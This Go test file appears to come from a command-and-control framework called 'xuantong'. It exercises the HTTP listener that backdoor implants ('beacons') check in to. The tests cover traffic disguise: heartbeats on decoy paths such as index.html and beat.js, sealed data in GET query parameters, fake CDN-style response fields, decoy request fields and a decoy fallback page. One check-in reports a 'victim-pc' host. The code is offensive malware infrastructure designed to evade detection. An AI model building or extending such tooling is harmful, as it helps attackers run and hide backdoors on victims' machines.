package httplisten

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"testing"

	"github.com/gin-gonic/gin"

	"xuantong/pkg/beaconprofile"
)

// request 发一次控制面请求：方法、路径与请求体由调用方给定。
func (b *testBeacon) request(method, path string, body []byte, headers map[string]string) *http.Response {
	b.env.t.Helper()
	full := b.env.srv.URL + b.env.profile.MountPath() + path
	var reader io.Reader
	if body != nil {
		reader = bytes.NewReader(body)
	}
	req, err := http.NewRequest(method, full, reader)
	if err != nil {
		b.env.t.Fatal(err)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		b.env.t.Fatal(err)
	}
	return resp
}

// envelopeWithExtra 合成带伪装字段的请求体：监听器按字段名解析，忽略伪装字段。
func (e *testEnv) envelopeWithExtra(data string) []byte {
	fields := map[string]string{
		e.profile.Envelope.RequestUserField: "test",
		e.profile.Envelope.RequestDataField: data,
	}
	for k, v := range e.profile.Transport.ExtraFields {
		if _, taken := fields[k]; taken {
			continue
		}
		fields[k] = v
	}
	body, _ := json.Marshal(fields)
	return body
}

// heartbeatGET 以 GET 形态心跳：上行密封数据放 query 参数。
func (b *testBeacon) heartbeatGET(path string) (json.RawMessage, int) {
	b.env.t.Helper()
	sealed := b.seal("heartbeat", nil)
	field := b.env.profile.Shapes.Heartbeat.QueryField
	resp := b.request(http.MethodGet, path+"?"+field+"="+url.QueryEscape(sealed), nil, map[string]string{
		b.env.profile.Crypto.IDHeader: b.id,
	})
	data, status := b.env.responseData(resp)
	if status != b.env.profile.Response.StatusOK || data == "" {
		return nil, status
	}
	return b.open("heartbeat", data), status
}

// 精确路径与带后缀路径必须同时可用：存量载荷不带后缀，新形态载荷带后缀。
func TestShapesExactAndSuffixPaths(t *testing.T) {
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Shapes.Alive.Suffixes = []string{"index.html"}
		p.Shapes.Heartbeat.Suffixes = []string{"beat.js"}
	})
	b := env.newBeacon()
	b.handshake()

	// 带后缀的上线请求同样命中。
	resp := b.request(http.MethodPost, env.api[0]+"/index.html",
		env.envelope(b.seal("alive", map[string]string{"hostname": "h", "username": "u"})),
		map[string]string{env.profile.Crypto.IDHeader: b.id})
	if _, status := env.responseData(resp); status != env.profile.Response.StatusOK {
		t.Fatalf("带后缀的上线状态 = %d", status)
	}

	// 带后缀的心跳同样命中。
	resp = b.request(http.MethodPost, env.api[1]+"/beat.js",
		env.envelope(b.seal("heartbeat", nil)),
		map[string]string{env.profile.Crypto.IDHeader: b.id})
	data, status := env.responseData(resp)
	if status != env.profile.Response.StatusOK {
		t.Fatalf("带后缀的心跳状态 = %d", status)
	}
	if len(data) == 0 {
		t.Fatal("带后缀的心跳应答为空")
	}
}

// 心跳 GET 形态：密封数据走 query，POST 同时仍然可用（超长回落路径）。
func TestShapesHeartbeatGET(t *testing.T) {
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Shapes.Heartbeat.MethodGET = true
		p.Shapes.Heartbeat.QueryField = "q"
		p.Shapes.Heartbeat.Suffixes = []string{"beat.js"}
	})
	b := env.newBeacon()
	b.handshake()

	raw, status := b.heartbeatGET(env.api[1] + "/beat.js")
	if status != env.profile.Response.StatusOK {
		t.Fatalf("GET 心跳状态 = %d", status)
	}
	if len(raw) != 0 {
		t.Fatalf("无任务时不应有任务载荷：%s", raw)
	}

	// POST 形态同时保留：后门超长时回落 POST。
	resp := b.request(http.MethodPost, env.api[1],
		env.envelope(b.seal("heartbeat", nil)),
		map[string]string{env.profile.Crypto.IDHeader: b.id})
	if _, status := env.responseData(resp); status != env.profile.Response.StatusOK {
		t.Fatalf("POST 心跳状态 = %d", status)
	}
}

// 心跳 GET 形态未开启时，GET 请求不被路由（回落伪装页/404）。
func TestShapesHeartbeatGETDisabled(t *testing.T) {
	env := newTestEnv(t, nil)
	b := env.newBeacon()
	b.handshake()
	resp := b.request(http.MethodGet, env.api[1]+"?q=x", nil, map[string]string{
		env.profile.Crypto.IDHeader: b.id,
	})
	resp.Body.Close()
	if resp.StatusCode == env.profile.Response.StatusOK {
		t.Fatal("未开启 GET 形态时不应接受 GET 心跳")
	}
}

// 响应伪装字段合并进信封响应，且不改写信封字段。
func TestShapesResponseExtraFields(t *testing.T) {
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Response.ExtraFields = map[string]string{"_": "ok", "cdn": "static"}
	})
	b := env.newBeacon()
	b.doHandshake()

	resp := b.request(http.MethodPost, env.api[0], env.envelope("x"), map[string]string{
		env.profile.Crypto.IDHeader:        b.id,
		env.profile.Crypto.HandshakeHeader: "rsa",
	})
	defer resp.Body.Close()
	var raw map[string]json.RawMessage
	if err := json.NewDecoder(resp.Body).Decode(&raw); err != nil {
		t.Fatal(err)
	}
	for field, want := range map[string]string{"_": "ok", "cdn": "static"} {
		var got string
		if err := json.Unmarshal(raw[field], &got); err != nil || got != want {
			t.Fatalf("响应伪装字段 %q = %q，期望 %q", field, got, want)
		}
	}
	if _, ok := raw[env.profile.Envelope.ResponseDataField]; !ok {
		t.Fatalf("信封数据字段丢失：%v", raw)
	}
}

// 请求伪装字段不影响监听器解析：请求体多出来的字段被忽略。
func TestShapesRequestExtraFieldsIgnored(t *testing.T) {
	env := newTestEnv(t, func(p *beaconprofile.Profile) {
		p.Transport.ExtraFields = map[string]string{"_": "static/app.js"}
	})
	b := env.newBeacon()
	b.doHandshake()
	resp := b.request(http.MethodPost, env.api[0], env.envelopeWithExtra(b.seal("alive", map[string]string{
		"hostname": "victim-pc", "username": "root",
	})), map[string]string{env.profile.Crypto.IDHeader: b.id})
	if _, status := env.responseData(resp); status != env.profile.Response.StatusOK {
		t.Fatalf("带伪装字段的上线状态 = %d", status)
	}
}

// 热重挂载：同一 Handler 可在新的 Gin 引擎上重复注册路由。
func TestShapesReregisterRoutes(t *testing.T) {
	env := newTestEnv(t, nil)
	b := env.newBeacon()
	b.handshake()

	app := gin.New()
	if err := env.handler.RegisterRoutes(app, env.api); err != nil {
		t.Fatalf("重复注册路由失败: %v", err)
	}
	srv := httptest.NewServer(app)
	defer srv.Close()

	old := env.srv
	env.srv = srv
	defer func() { env.srv = old }()

	resp := b.request(http.MethodPost, env.api[1], env.envelope(b.seal("heartbeat", nil)),
		map[string]string{env.profile.Crypto.IDHeader: b.id})
	if _, status := env.responseData(resp); status != env.profile.Response.StatusOK {
		t.Fatalf("新引擎上的心跳状态 = %d", status)
	}
}
